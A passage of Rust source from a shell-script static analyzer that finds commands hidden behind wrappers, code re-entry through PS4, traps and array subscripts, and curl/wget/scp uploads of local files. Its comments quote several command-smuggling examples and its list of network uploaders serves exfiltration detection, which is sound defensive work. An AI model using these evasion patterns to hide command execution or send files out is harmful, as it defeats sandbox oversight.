                        let quoted = Interpreter::part_is_quoted(word, i)
                            && (!word.has_unquoted_glob || word.part_quoted.contains(&true));
                        splits |= !quoted || may_be_many_words(part);
                    }
                }
            }
        }
        Self {
            literal,
            shown,
            prefix,
            splits: splits || glob,
            glob,
            compound_name,
            assigns: Interpreter::is_decl_assignment_word(word),
        }
    }

    fn lit(text: impl Into<String>) -> Self {
        let text = text.into();
        Self {
            literal: Some(text.clone()),
            shown: Some(text),
            prefix: String::new(),
            splits: false,
            glob: false,
            compound_name: None,
            assigns: false,
        }
    }

    fn unknown() -> Self {
        Self {
            literal: None,
            shown: None,
            prefix: String::new(),
            splits: true,
            glob: false,
            compound_name: None,
            assigns: false,
        }
    }

    /// Computed, and could expand to an option.
    fn may_be_option(&self) -> bool {
        self.literal.is_none() && (self.prefix.is_empty() || self.prefix.starts_with('-'))
    }

    fn is(&self, text: &str) -> bool {
        self.literal.as_deref() == Some(text)
    }

    /// Whether one of the words this becomes could be `text`. A glob becomes
    /// itself or matching names, so its literal ends must fit: `src/*` and
    /// `*.rs` are never `-exec`.
    fn may_be(&self, text: &str) -> bool {
        if let Some(literal) = &self.literal {
            return literal == text;
        }
        if !self.glob {
            return true;
        }
        let Some(pattern) = &self.shown else {
            return true;
        };
        let suffix = pattern
            .rfind(['*', '?', ']', ')'])
            .map_or("", |end| &pattern[end + 1..]);
        // `shopt -s nocaseglob` matches either case.
        let text = text.to_ascii_lowercase();
        text.starts_with(&self.prefix.to_ascii_lowercase())
            && text.ends_with(&suffix.to_ascii_lowercase())
    }
}

/// A command another command runs, found by [`Walker::wrapped_commands`].
enum Wrapped {
    /// Runs `argv[0]` with the rest as arguments. `from_source` is false when
    /// the runner synthesized the name (`flock -c` → `bash -c`), so it is
    /// checked but not reported as a command of this script.
    Command { argv: Vec<Arg>, from_source: bool },
    /// Runs something analysis cannot name.
    Unknown,
}

/// Whether `"part"` can become more than one word, as `"$@"` does. Errs
/// toward true: `"${x:-$@}"` and a reference to `a[@]` do too.
fn may_be_many_words(part: &WordPart) -> bool {
    match part {
        WordPart::Literal(_)
        | WordPart::CommandSubstitution(_)
        | WordPart::ProcessSubstitution { .. }
        | WordPart::ArithmeticExpansion(_)
        | WordPart::Length(_)
        | WordPart::ArrayLength(_) => false,
        WordPart::Variable(name) => name == "@",
        WordPart::ArrayAccess { index, .. } => index.contains('@'),
        // Only a default is a word of its own: the `@` in `"${x%@*}"` is text.
        WordPart::ParameterExpansion {
            name,
            operator,
            operand,
            ..
        } => {
            let is_word = matches!(
                operator,
                ParameterOp::UseDefault
                    | ParameterOp::AssignDefault
                    | ParameterOp::UseReplacement
                    | ParameterOp::Error
            );
            name.contains('@') || (is_word && operand.contains('@'))
        }
        WordPart::Substring { name, .. } | WordPart::Transformation { name, .. } => {
            name.contains(['@', '!'])
        }
        _ => true,
    }
}

/// `-W` of `compgen` and `complete`, alone or in an option cluster.
fn is_word_list(arg: &Arg) -> bool {
    match arg.literal.as_deref() {
        Some(text) => text.starts_with('-') && text.contains('W'),
        None => arg.may_be_option(),
    }
}

/// Whether pathname expansion may replace `word`. `name[1]` counts: it is a
/// pattern to every command but the declaration builtins.
fn word_globs(word: &Word) -> bool {
    unquoted_text(word, |text| {
        let mut open = false;
        let mut chars = text.chars();
        while let Some(ch) = chars.next() {
            match ch {
                '\\' => {
                    chars.next();
                }
                '*' | '?' => return true,
                '[' => open = true,
                ']' if open => return true,
                _ => {}
            }
        }
        // Across parts (`[$x]`) the closing bracket may be elsewhere.
        (open && word.parts.len() > 1) || Interpreter::has_extglob_op(text)
    })
}

/// Whether `test` holds for an unquoted literal piece of `word`.
fn unquoted_text(word: &Word, test: impl Fn(&str) -> bool) -> bool {
    (!word.quoted || word.has_unquoted_glob)
        && word.parts.iter().enumerate().any(|(i, part)| {
            let quoted = word.part_quoted.get(i).copied().unwrap_or(false);
            matches!(part, WordPart::Literal(t) if !quoted && test(t))
        })
}

impl Walker {
    /// Checks that depend on what a command does with its arguments: wrappers,
    /// command runners, and builtins that turn data back into code.
    ///
    /// THREAT[TM-ESC-032]: every command the interpreter can dispatch from
    /// this one must either appear in `commands` or make the script opaque.
    fn inspect_command(&mut self, name: &str, args: &[Arg], ctx: CommandPlacement, depth: usize) {
        if depth > MAX_WRAPPER_DEPTH {
            self.out.has_dynamic_commands = true;
            return;
        }
        if is_interpreter_reentry(Some(name)) {
            self.out.has_interpreter_reentry = true;
        }
        self.inspect_tracing(name, args, depth > 0);
        match name {
            "trap" => self.inspect_trap(args),
            "alias" => {
                // An alias body is script text, parsed when the alias is used.
                if args.iter().any(|a| match &a.literal {
                    Some(text) => text.contains('='),
                    None => true,
                }) {
                    self.out.has_interpreter_reentry = true;
                }
            }
            // `-C cmd` / `-F func` run code for each completion.
            // `-W list` is expanded like a double-quoted string.
            "compgen" | "complete" => {
                self.flag_option_letters(args, &['C', 'F']);
                for text in args.iter().filter_map(|a| a.literal.as_deref()) {
                    if has_substitution_syntax(text) || text.contains("@P") {
                        self.out.has_interpreter_reentry = true;
                    }
                }
                if args.iter().any(|a| a.literal.is_none()) && args.iter().any(is_word_list) {
                    self.out.has_interpreter_reentry = true;
                }
            }
            // `-s` and `-e -` run a command from the history again.
            "fc" => self.flag_option_letters(args, &['s', 'e']),
            // `-C callback` runs code every `-c` lines.
            "mapfile" | "readarray" => {
                self.flag_option_letters(args, &['C']);
                self.check_name_operands(args);
            }
            "read" | "getopts" => self.check_name_operands(args),
            // `unset 'c[$(cmd)]'` expands the key of an associative array.
            "unset" => {
                // Without `-v` it can remove a function.
                if !args.first().is_some_and(|a| a.is("-v")) {
                    let names = args.iter().filter(|a| a.splits || !a.prefix.contains('['));
                    self.skipped.extend(names.map(|a| a.literal.clone()));
                }
                for name in args.iter().filter_map(|a| a.literal.as_deref()) {
                    self.check_arithmetic(name);
                }
            }
            "printf" => {
                let mut iter = args.iter();
                while let Some(arg) = iter.next() {
                    match arg.literal.as_deref() {
                        Some("-v") => {
                            if let Some(target) = iter.next() {
                                self.check_name_arg(target);
                            }
                        }
                        Some(text) if text.starts_with("-v") => {
                            self.check_variable_target(&text[2..]);
                        }
                        _ => {}
                    }
                }
            }
            n if DECLARATION_BUILTINS.contains(&n) => self.inspect_declaration(args),
            "awk" | "gawk" | "mawk" | "nawk" => self.inspect_awk(args),
            // `env PS4=… cmd`, like `PS4=… cmd`. With a computed argument
            // the script is dynamic anyway (`via_parser`).
            "env" => {
                let known = args.iter().map_while(|a| a.literal.clone());
                let known: Vec<String> = known.collect();
                for name in crate::builtins::environ::env_assigned_names(&known) {
                    self.check_variable_target(&name);
                }
            }
            _ => {}
        }
        // A path runs a script file whose commands are not in this one.
        if name.contains('/') {
            self.out.has_interpreter_reentry = true;
        }
        for wrapped in self.wrapped_commands(name, args) {
            match wrapped {
                Wrapped::Unknown => self.out.has_dynamic_commands = true,
                Wrapped::Command { argv, from_source } => {
                    let Some((head, rest)) = argv.split_first() else {
                        continue;
                    };
                    let inner = head.literal.clone();
                    if from_source {
                        if !self.budget() {
                            return;
                        }
                        self.out.commands.push(AnalyzedCommand {
                            name: inner.clone(),
                            args: rest.iter().map(|a| a.shown.clone()).collect(),
                            context: ctx,
                            assignments: Vec::new(),
                        });
                    }
                    if matches!(name, "command" | "exec") {
                        self.skipped.extend(inner.clone().map(Some));
                    }
                    match inner {
                        Some(inner) => self.inspect_command(&inner, rest, ctx, depth + 1),
                        None => self.out.has_dynamic_commands = true,
                    }
                }
            }
        }
    }

    /// Commands `name args` runs itself, in the order it runs them.
    fn wrapped_commands(&self, name: &str, args: &[Arg]) -> Vec<Wrapped> {
        match name {
            "builtin" => {
                let start = usize::from(args.first().is_some_and(|a| a.is("--")));
                prefix_command(args, start)
            }
            "command" => {
                // Mirrors `execute_command_builtin`: `-v`/`-V` only describe.
                let mut i = 0;
                while let Some(arg) = args.get(i) {
                    match arg.literal.as_deref() {
                        Some("-v" | "-V") => return Vec::new(),
                        Some("-p") => i += 1,
                        Some("--") => {
                            i += 1;
                            break;
                        }
                        Some(_) => break,
                        None => return vec![Wrapped::Unknown],
                    }
                }
                prefix_command(args, i)
            }
            "exec" => {
                // Mirrors `execute_exec_builtin`.
                let mut i = 0;
                while let Some(arg) = args.get(i) {
                    match arg.literal.as_deref() {
                        Some("--") => {
                            i += 1;
                            break;
                        }
                        Some("-c" | "-l" | "-cl" | "-lc") => i += 1,
                        Some("-a") if args.len() > i + 1 => i += 2,
                        Some(_) => break,
                        None => return vec![Wrapped::Unknown],
                    }
                }
                prefix_command(args, i)
            }
            "env" => via_parser(args, |a| {
                crate::builtins::environ::env_wrapped_command(a).map(|c| c.map(|c| (c, None)))
            }),
            "timeout" => via_parser(args, |a| {
                crate::builtins::timeout::timeout_wrapped_command(a).map(|c| Some((c, None)))
            }),
            "xargs" => via_parser(args, |a| {
                crate::builtins::pipeline::xargs_wrapped_command(a)
                    .map(|(c, replace)| Some((c, Some(replace))))
            }),
            n if crate::builtins::sysextra::RUNNER_NAMES.contains(&n) => via_parser(args, |a| {
                crate::builtins::sysextra::runner_wrapped_command(n, a)
                    .map(|c| c.map(|c| (c, None)))
            }),
            // Not bashkit builtins (a host may register them): options are
            // not modelled, so any option makes the wrapped command unknown.
            "doas" | "setsid" => {
                if args
                    .first()
                    .is_some_and(|a| a.literal.as_deref().is_none_or(|t| t.starts_with('-')))
                {
                    vec![Wrapped::Unknown]
                } else {
                    prefix_command(args, 0)
                }
            }
            "find" => find_exec_commands(args),
            "man" => {
                // `man NAME` runs `NAME --help` for a registered program.
                for arg in args {
                    match arg.literal.as_deref() {
                        Some(text)
                            if text.starts_with('-')
                                || (!text.is_empty()
                                    && text.bytes().all(|b| b.is_ascii_digit())) => {}
                        // A shell builtin's page comes from `help NAME`.
                        Some(text) if crate::builtins::BASH_BUILTIN_NAMES.contains(&text) => {
                            return vec![Wrapped::Command {
                                argv: vec![Arg::lit("help"), Arg::lit(text)],
                                from_source: false,
                            }];
                        }
                        Some(_) => {
                            return vec![Wrapped::Command {
                                argv: vec![arg.clone(), Arg::lit("--help")],
                                from_source: true,
                            }];
                        }
                        None => return vec![Wrapped::Unknown],
                    }
                }
                Vec::new()
            }
            _ => Vec::new(),
        }
    }

    /// `trap ACTION SIGNAL…` stores ACTION as script text for later.
    fn inspect_trap(&mut self, args: &[Arg]) {
        let mut operands = args;
        while let Some((first, rest)) = operands.split_first() {
            match first.literal.as_deref() {
                Some("-p" | "-l" | "-P") => operands = rest,
                Some("--") => {
                    operands = rest;
                    break;
                }
                _ => break,
            }
        }
        if operands.iter().any(|a| a.literal.is_none()) {
            self.out.has_interpreter_reentry = true;
            return;
        }
        let Some(action) = operands.first().and_then(|a| a.literal.as_deref()) else {
            return;
        };
        // One operand, `-`, or an empty action resets or ignores signals; a
        // leading number means every operand is a signal (bash).
        let resets = operands.len() < 2
            || action.is_empty()
            || action == "-"
            || action.bytes().all(|b| b.is_ascii_digit());
        if !resets {
            self.out.has_interpreter_reentry = true;
        }
    }

    /// Flags the script when any short option cluster holds one of `letters`,
    /// or an argument is computed and could be such an option.
    fn flag_option_letters(&mut self, args: &[Arg], letters: &[char]) {
        for arg in args {
            match arg.literal.as_deref() {
                Some(text) if text.starts_with('-') && !text.starts_with("--") => {
                    if text[1..].chars().any(|c| letters.contains(&c)) {
                        self.out.has_interpreter_reentry = true;
                    }
                }
                Some(_) => {}
                None if arg.prefix.is_empty() || arg.prefix.starts_with('-') => {
                    self.out.has_interpreter_reentry = true;
                }
                None => {}
            }
        }
    }

    /// Records what decides whether tracing could run a `PS4` that the script
    /// writes without naming it. `getopts` is no such write: one option letter
    /// is too short to hold code.
    fn inspect_tracing(&mut self, name: &str, args: &[Arg], wrapped: bool) {
        let computed_write = match name {
            "set" | "shopt" => {
                self.may_trace |= may_enable_xtrace(name, args);
                false
            }
            "read" => args.iter().any(|a| a.literal.is_none()),
            // The names come from a file.
            "dotenv" => true,
            // `printf "$o" …` with `-v PS4` in `$o`.
            "printf" => args.first().is_some_and(Arg::may_be_option),
            n if DECLARATION_BUILTINS.contains(&n) => {
                let nameref = args
                    .iter()
                    .map_while(|a| a.literal.as_deref().filter(|t| t.starts_with(['-', '+'])))
                    .any(|options| options.contains('n'));
                if nameref {
                    for arg in args.iter().filter_map(|a| a.literal.as_deref()) {
                        if let Some((_, target)) = arg.split_once('=') {
                            self.check_variable_target(target);
                        }
                    }
                }
                // `command declare a=$x` and `declare a"="$x` split `$x`: more
                // names.
                nameref || args.iter().any(|a| a.splits && (wrapped || !a.assigns))
            }
            _ => false,
        };
        self.computed_write |= computed_write;
    }

    /// `declare`/`local`/…: each operand names a variable, possibly with an
    /// arithmetic subscript the builtin evaluates.
    fn inspect_declaration(&mut self, args: &[Arg]) {
        for arg in args {
            if let Some(name) = &arg.compound_name {
                self.check_variable_target(name);
                continue;
            }
            // `declare a[1]=x`: an assignment operand is not globbed.
            let assignment = arg
                .shown
                .as_ref()
                .filter(|t| arg.glob && Interpreter::is_assignment_prefix(t));
            match arg.literal.as_ref().or(assignment) {
                Some(text) if text.starts_with('-') || text.starts_with('+') => {}
                Some(text) => {
                    let name = text.split_once('=').map_or(text.as_str(), |(n, _)| n);
                    self.check_variable_target(name);
                    if name.contains('[') {
                        // The first `=` may sit in the key (`c[${q:=$(cmd)}]=1`).
                        self.check_arithmetic(text);
                    }
                }
                None => match arg.prefix.split_once('=') {
                    // `local x="$1"`: the name is literal, the value is data.
                    // An `=` inside the key ends no name.
                    Some((name, _)) if !name.contains('[') || name.ends_with(']') => {
                        self.check_variable_target(name);
                    }
                    _ => self.out.has_dynamic_commands = true,
                },
            }
        }
    }

    /// Operands of `read`/`mapfile`/`getopts` that name variables.
    fn check_name_operands(&mut self, args: &[Arg]) {
        for arg in args {
            if let Some(text) = &arg.literal
                && !text.starts_with('-')
            {
                self.check_variable_target(text);
            }
        }
    }

    fn check_name_arg(&mut self, arg: &Arg) {
        match &arg.literal {
            Some(text) => self.check_variable_target(text),
            None => self.out.has_dynamic_commands = true,
        }
    }

    /// A variable a command assigns: prompt variables hold code, and a
    /// subscript is evaluated arithmetically.
    fn check_variable_target(&mut self, name: &str) {
        let (base, subscript) = match name.split_once('[') {
            Some((base, rest)) => (base, Some(rest)),
            None => (name, None),
        };
        let base = base.trim_end_matches('+');
        if PROMPT_VARIABLES.contains(&base) {
            self.out.has_interpreter_reentry = true;
        }
        if let Some(subscript) = subscript {
            self.check_arithmetic(subscript);
        }
    }

    /// Arithmetic text the interpreter reparses at runtime; a substitution in
    /// it runs a command this AST does not retain. (A bare `$` is a variable
    /// reference, not a dispatch.) `${PS4…}` in it may assign.
    fn check_arithmetic(&mut self, expr: &str) {
        let mut references = expr.split("${").skip(1);
        if references.any(|r| PROMPT_VARIABLES.iter().any(|name| r.starts_with(name))) {
            self.out.has_interpreter_reentry = true;
        }
        // `${!r}`: the target is a runtime name, as in a word.
        if expr.contains("${!") {
            self.out.has_dynamic_commands = true;
        }
        if has_substitution_syntax(expr) {
            self.out.has_command_substitution = true;
            self.out.has_dynamic_commands = true;
        }
    }

    /// Walk an operand (`${x:-…}`) as the interpreter reads it, which is not
    /// how it is written: `${s/b/'$'\'${PS4=$x}''}` assigns.
    fn walk_operand(
        &mut self,
        operator: &ParameterOp,
        operand: &str,
        quoted: bool,
        ctx: CommandPlacement,
    ) {
        let parse = |text: &str, max_depth, max_fuel| {
            Interpreter::operand_as_expanded(operator, text, quoted, max_depth, max_fuel)
        };
        self.walk_reparsed(operand, parse, ctx);
    }

    /// The key in a part's name (`c[$(cmd)]` in `${c[$(cmd)]:-d}`).
    fn walk_element_key(&mut self, name: &str, ctx: CommandPlacement) {
        if let Some((_, key)) = name.split_once('[') {
            self.walk_key(key.strip_suffix(']').unwrap_or(key), ctx);
        }
    }

    /// THREAT[TM-ESC-032]: reading an associative array element expands its
    /// key, so commands in the key run whatever operator follows. The array's
    /// type is not known here; every subscript counts.
    fn walk_key(&mut self, key: &str, ctx: CommandPlacement) {
        self.walk_reparsed(key, Parser::parse_assoc_key, ctx);
    }

    fn walk_reparsed(
        &mut self,
        text: &str,
        parse: impl Fn(&str, usize, usize) -> crate::Result<Word>,
        ctx: CommandPlacement,
    ) {
        if !text.contains(['$', '`', '<', '>']) {
            return;
        }
        if self.operand_depth >= self.max_depth.max(1) {
            self.out.has_dynamic_commands = true;
            return;
        }
        let word = match parse(text, self.max_depth, self.max_fuel) {
            Ok(word) => word,
            Err(_) => {
                // A failed reparse leaves potential commands unknown.
                self.out.has_dynamic_commands = true;
                return;
            }
        };
        self.operand_depth += 1;
        self.walk_word_parts(&word, ctx);
        self.operand_depth -= 1;
    }

    /// `awk` runs commands through `system()`, `getline` from a command, and
    /// `print … | cmd`; `-f` loads a program analysis cannot see.
    ///
    /// THREAT[TM-ESC-032]: awk's own parsers read the arguments and the
    /// program, so a `"` in a regex or a second `-e` hides nothing.
    fn inspect_awk(&mut self, args: &[Arg]) {
        let computed = |a: &Arg| a.literal.is_none();
        let Ok(awk) = crate::builtins::awk::programs(&placeholder_texts(args)) else {
            // It runs nothing, unless a computed argument changes that.
            self.out.has_dynamic_commands |= args.iter().any(computed);
            return;
        };
        self.out.has_interpreter_reentry |= awk.may_run_commands;
        // Of the computed arguments only a value (`-v n="$x"`) or an operand
        // is harmless: not a program, and not text that splits into more.
        let (read, operands) = args.split_at(args.len() - awk.operands);
        // After `-e`, the first operand could still be an option, and the one
        // after a glob too: a glob can become no word at all (`nullglob`).
        let first = operands.iter().position(|a| !a.glob || a.may_be_option());
        let may_be_read = first.is_some_and(|i| {
            let dash = |text: &String| i > 0 && text.starts_with('-');
            operands[i].may_be_option() || operands[i].literal.as_ref().is_some_and(dash)
        });
        let hides = read.iter().any(|a| computed(a) && a.splits)
            || awk.text.contains(PLACEHOLDER)
            || (!awk.positional && may_be_read);
        self.out.has_dynamic_commands |= hides;
    }
}

/// True when `set`/`shopt` with these arguments could turn on `set -x`. Any
/// computed argument could: `set -o x$t`.
fn may_enable_xtrace(name: &str, args: &[Arg]) -> bool {
    if matches!(args, [sign, option] if sign.is("+o") && option.is("xtrace")) {
        return false;
    }
    args.iter()
        // `set -- "$@"` sets positional parameters.
        .take_while(|a| name != "set" || !a.is("--"))
        .any(|a| match a.literal.as_deref() {
            Some(text) => text == "xtrace" || (text.starts_with('-') && text.contains('x')),
            None => true,
        })
}

/// True when text the interpreter reparses could run a command.
///
/// `${x@P}` runs the substitutions in `x`. It counts whatever follows it, but
/// only after a `$`: the key of `m[me@Paris]` is plain text.
fn has_substitution_syntax(text: &str) -> bool {
    text.contains("$(")
        || text.contains('`')
        || text.contains("<(")
        || text.contains(">(")
        || text
            .split_once('$')
            .is_some_and(|(_, rest)| rest.contains("@P"))
}

/// The command starting at `args[start]` of a prefix wrapper.
fn prefix_command(args: &[Arg], start: usize) -> Vec<Wrapped> {
    if args[..start.min(args.len())]
        .iter()
        .any(|a| a.literal.is_none())
    {
        return vec![Wrapped::Unknown];
    }
    match args.get(start..) {
        Some(rest) if !rest.is_empty() => {
            if rest[0].literal.is_none() {
                return vec![Wrapped::Unknown];
            }
            vec![Wrapped::Command {
                argv: rest.to_vec(),
                from_source: true,
            }]
        }
        _ => Vec::new(),
    }
}

/// Marks a computed argument: a control byte that `analyze` rejects in input,
/// so it cannot collide.
const PLACEHOLDER: char = '\u{1}';

/// The texts of `args` for a builtin's parser, with a unique placeholder for
/// each computed one.
fn placeholder_texts(args: &[Arg]) -> Vec<String> {
    let text = |(i, a): (usize, &Arg)| {
        a.literal
            .clone()
            .unwrap_or_else(|| format!("{PLACEHOLDER}{i}{PLACEHOLDER}"))
    };
    args.iter().enumerate().map(text).collect()
}

/// The argument that a builtin's parser returned as `text`.
fn restore_arg(text: &str, args: &[Arg]) -> Arg {
    text.strip_prefix(PLACEHOLDER)
        .and_then(|t| t.strip_suffix(PLACEHOLDER)?.parse::<usize>().ok())
        .and_then(|i| args.get(i).cloned())
        .unwrap_or_else(|| Arg::lit(text))
}

/// Resolve a wrapper with the builtin's own argument parser, so analysis and
/// execution agree on where the wrapped command starts.
///
/// Computed arguments are replaced by placeholders. A placeholder the
/// parser consumed as an option or value could have changed the parse, so
/// the result is then unknown. `parse` returns the argv and, for `xargs`, its
/// `-I` replace string (`Some(None)` when it has none).
fn via_parser(
    args: &[Arg],
    parse: impl Fn(&[String]) -> std::result::Result<Option<(Vec<String>, Option<Option<String>>)>, ()>,
) -> Vec<Wrapped> {
    let texts = placeholder_texts(args);
    let computed: Vec<usize> = args
        .iter()
        .enumerate()
        .filter(|(_, a)| a.literal.is_none())
        .map(|(i, _)| i)
        .collect();
    let (argv, xargs_replace) = match parse(&texts) {
        Ok(Some(found)) => found,
        // Nothing runs, unless a computed argument could have changed that.
        Ok(None) | Err(()) if computed.is_empty() => return Vec::new(),
        Ok(None) | Err(()) => return vec![Wrapped::Unknown],
    };
    // Every computed argument must survive as a whole argument of the
    // wrapped command, at or after its name.
    let Some(start) = texts.len().checked_sub(argv.len()) else {
        return vec![Wrapped::Unknown];
    };
    let is_suffix = texts[start..] == argv[..];
    // `busybox /bin/rm` runs `rm`: the name is only shortened.
    let is_applet = !is_suffix
        && texts.get(start).and_then(|t| t.rsplit('/').next()) == argv.first().map(String::as_str)
        && texts.get(start + 1..) == argv.get(1..);
    if computed
        .iter()
        .any(|&i| !(is_suffix || is_applet) || i <= start)
    {
        // A computed wrapped-command name, or a computed option.
        return vec![Wrapped::Unknown];
    }
    if argv.is_empty() {
        return Vec::new();
    }
    let mut out: Vec<Arg> = if is_suffix {
        args[start..].to_vec()
    } else if is_applet {
        let mut out = args[start..].to_vec();
        out[0] = Arg::lit(argv[0].clone());
        out
    } else {
        argv.iter().map(|t| Arg::lit(t.clone())).collect()
    };
    let mut from_source = is_suffix || is_applet;
    if let Some(replace) = xargs_replace {
        if !is_suffix {
            // `xargs` alone runs `echo`; nothing of the script's is hidden.
            from_source = false;
        }
        if let Some(replace) = replace {
            for arg in &mut out {
                // An item from stdin takes its place, as one word.
                if arg.literal.as_ref().is_some_and(|t| t.contains(&replace)) {
                    *arg = Arg {
                        splits: false,
                        ..Arg::unknown()
                    };
                }
            }
            if out[0].literal.is_none() {
                // `xargs -I{} {}`: the command name comes from stdin.
                return vec![Wrapped::Unknown];
            }
        } else {
            // Items read from stdin are appended.
            out.push(Arg::unknown());
        }
    }
    vec![Wrapped::Command {
        argv: out,
        from_source,
    }]
}

const FIND_ACTIONS: &[&str] = &["-exec", "-execdir", "-ok", "-okdir"];
const FIND_TERMINATORS: &[&str] = &[";", r"\;", "+"];

/// Commands `find … -exec CMD … ;` runs (also `-execdir`, `-ok`, `-okdir`,
/// and the `{} +` batch form).
fn find_exec_commands(args: &[Arg]) -> Vec<Wrapped> {
    let may_end = |a: &Arg| FIND_TERMINATORS.iter().any(|t| a.may_be(t));
    // `find ~ -name x`: even as `-exec`, `~` would run `-name`.
    let starts_at_home = args
        .first()
        .is_some_and(|a| a.shown.as_deref() == Some("~"))
        && args
            .get(1)
            .is_none_or(|a| a.literal.as_deref().is_some_and(|t| t.starts_with('-')));
    // A computed argument could itself be `-exec` when a terminator, which may
    // be computed too, follows (`"$a" "$b" "$c"`), or split into a whole action
    // when unquoted. A glob splits only into names that fit its pattern.
    let may_act = |a: &Arg| {
        FIND_ACTIONS
            .iter()
            .chain(FIND_TERMINATORS)
            .chain(&["{}"])
            .any(|t| a.may_be(t))
    };
    let last_end = args.iter().rposition(may_end);
    if args
        .iter()
        .enumerate()
        .skip(usize::from(starts_at_home))
        .any(|(i, a)| a.literal.is_none() && may_act(a) && (a.splits || Some(i) < last_end))
    {
        return vec![Wrapped::Unknown];
    }
    let argvs = match crate::builtins::find::exec_commands(&placeholder_texts(args)) {
        Ok(argvs) => argvs
            .iter()
            .map(|argv| argv.iter().map(|text| restore_arg(text, args)).collect())
            .collect(),
        Err(()) => scan_find_actions(args),
    };
    // A glob can become no word at all (`nullglob`), or two, and shift which
    // `-exec` is an action and which a value (`-name zz* -exec ! -exec cmd`).
    // Then every `-exec` must be an action here, so that none is missed.
    let is_action = |a: &&Arg| FIND_ACTIONS.iter().any(|t| a.is(t));
    if args.iter().any(|a| a.literal.is_none())
        && argvs.len() != args.iter().filter(is_action).count()
    {
        return vec![Wrapped::Unknown];
    }
    argvs
        .into_iter()
        .filter(|argv: &Vec<Arg>| !argv.is_empty())
        .map(|mut argv| {
            for arg in &mut argv {
                // The path find substitutes for `{}`.
                if arg.literal.as_ref().is_some_and(|t| t.contains("{}")) {
                    *arg = Arg::unknown();
                }
            }
            if argv[0].literal.is_none() {
                return Wrapped::Unknown;
            }
            Wrapped::Command {
                argv,
                from_source: true,
            }
        })
        .collect()
}

/// The actions of a `find` command that does not parse here: with a computed
/// number (`-size 9*`), or a mistake, so that nothing runs.
fn scan_find_actions(args: &[Arg]) -> Vec<Vec<Arg>> {
    let mut found = Vec::new();
    let mut i = 0;
    while i < args.len() {
        if !FIND_ACTIONS.iter().any(|t| args[i].is(t)) {
            i += 1;
            continue;
        }
        let start = i + 1;
        let mut end = start;
        // As in find's parser, `+` ends an action only after `{}`.
        while end < args.len()
            && !(args[end].is(";")
                || args[end].is(r"\;")
                || args[end].is("+") && end > start && args[end - 1].is("{}"))
        {
            end += 1;
        }
        found.push(args[start..end].to_vec());
        i = end + 1;
    }
    found
}

/// A local file a network command would send, found by
/// [`ScriptAnalysis::file_uploads`].
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct AnalyzedUpload {
    /// Network command that sends the file (`curl`, `wget`, `scp`).
    pub command: String,
    /// Option that names the file (`-d`, `--data-binary`, `-F`, `-T`,
    /// `--post-file`), or `None` for an `scp` source operand.
    pub option: Option<String>,
    /// Local path, or `None` when the argument is not fully literal.
    pub path: Option<String>,
    /// Where the command sits.
    pub context: CommandPlacement,
}

impl ScriptAnalysis {
    /// Local files that `curl`, `wget`, or `scp` would read and send, in
    /// source order.
    ///
    /// Decision: a derived view over [`commands`](Self::commands), not a
    /// stored field, so the serialized shape stays stable. It covers the
    /// flags that read a file into the request body (`curl -d @f`,
    /// `--data-binary @f`, `--data-urlencode name@f`, `--json @f`,
    /// `-F k=@f`/`k=<f`, `-T f`; `wget --post-file`/`--body-file`) and `scp`
    /// sources when the last operand is remote. `@-`/`-` (stdin) is skipped.
    /// Commands behind a [wrapper](COMMAND_WRAPPERS) (`sudo curl …`) are
    /// seen through. Advisory like the rest of analysis: a host that blocks
    /// exfiltration still relies on the network allowlist.
    pub fn file_uploads(&self) -> Vec<AnalyzedUpload> {
        let mut out = Vec::new();
        for cmd in &self.commands {
            let Some(name) = cmd.name.as_deref() else {
                continue;
            };
            let (name, args) = match unwrap_network_command(name, &cmd.args) {
                Some(found) => found,
                None => continue,
            };
            let mut push = |option: Option<&str>, path: Option<String>| {
                out.push(AnalyzedUpload {
                    command: name.to_owned(),
                    option: option.map(str::to_owned),
                    path,
                    context: cmd.context,
                });
            };
            match name {
                "curl" => curl_uploads(args, &mut push),
                "wget" => wget_uploads(args, &mut push),
                "scp" => scp_uploads(args, &mut push),
                _ => {}
            }
        }
        out
    }
}

const NETWORK_UPLOADERS: &[&str] = &["curl", "wget", "scp"];

/// The network command and its arguments, looking through wrappers such as
/// `sudo` or `env FOO=1` to the first argument that names one.
fn unwrap_network_command<'a>(
    name: &'a str,
    args: &'a [Option<String>],
) -> Option<(&'a str, &'a [Option<String>])> {
    if NETWORK_UPLOADERS.contains(&name) {
        return Some((name, args));
    }
    // Wrappers the walker resolves already have their wrapped command as its
    // own entry in `commands`; only look inside the ones it does not run.
    if !is_command_wrapper(name) || resolved_by_walker(name) {
        return None;
    }
    args.iter().enumerate().find_map(|(i, arg)| {
        let arg = arg.as_deref()?;
        NETWORK_UPLOADERS
            .iter()
            .find(|n| **n == arg)
            .map(|n| (*n, &args[i + 1..]))
    })
}

/// Wrappers [`Walker::wrapped_commands`] resolves into their own entries.
fn resolved_by_walker(name: &str) -> bool {
    matches!(
        name,
        "builtin" | "command" | "exec" | "env" | "timeout" | "xargs"
    ) || crate::builtins::sysextra::RUNNER_NAMES.contains(&name)
}

/// The file that a value of this curl option sends, if it takes one.
// Decision: options are read with the builtin's own tables, so a spelling that
// the builtin takes (`--data-bin @f`) cannot hide an upload here.
fn curl_upload(option: Opt<Curl>) -> Option<fn(&str) -> Option<&str>> {
    let Opt::Do(option) = option else {
        return None;
    };
    match option {
        Curl::Data | Curl::DataBinary | Curl::Json | Curl::Header => Some(at_file),
        Curl::DataUrlencode => Some(urlencode_file),
        Curl::UrlQuery => Some(url_query_file),
        Curl::Form => Some(form_file),
        Curl::UploadFile => Some(plain_file),
        _ => None,
    }
}

/// `@file` (curl `-d`, `--data-binary`, `--json`). `--data-raw` sends `@`
/// literally, so it is not listed.
fn at_file(value: &str) -> Option<&str> {
    value
        .strip_prefix('@')
        .filter(|p| !p.is_empty() && *p != "-")
}

/// `--data-urlencode`: `@file` or `name@file`, unless an `=` comes first.
fn urlencode_file(value: &str) -> Option<&str> {
    let at = value.find('@')?;
    if value[..at].contains('=') {
        return None;
    }
    Some(&value[at + 1..]).filter(|p| !p.is_empty() && *p != "-")
}

/// `--url-query`: the same, but what follows a `+` is sent as it is.
fn url_query_file(value: &str) -> Option<&str> {
    urlencode_file(value).filter(|_| !value.starts_with('+'))
}

/// `-F name=@file[;type=…]` or `name=<file`, also with the path in quotes.
fn form_file(value: &str) -> Option<&str> {
    let (_, rest) = value.split_once('=')?;
    let path = rest.strip_prefix('@').or_else(|| rest.strip_prefix('<'))?;
    let path = match path.strip_prefix('"').and_then(|p| p.split_once('"')) {
        Some((quoted, _)) => quoted,
        None => path.split(';').next().unwrap_or(path),
    };
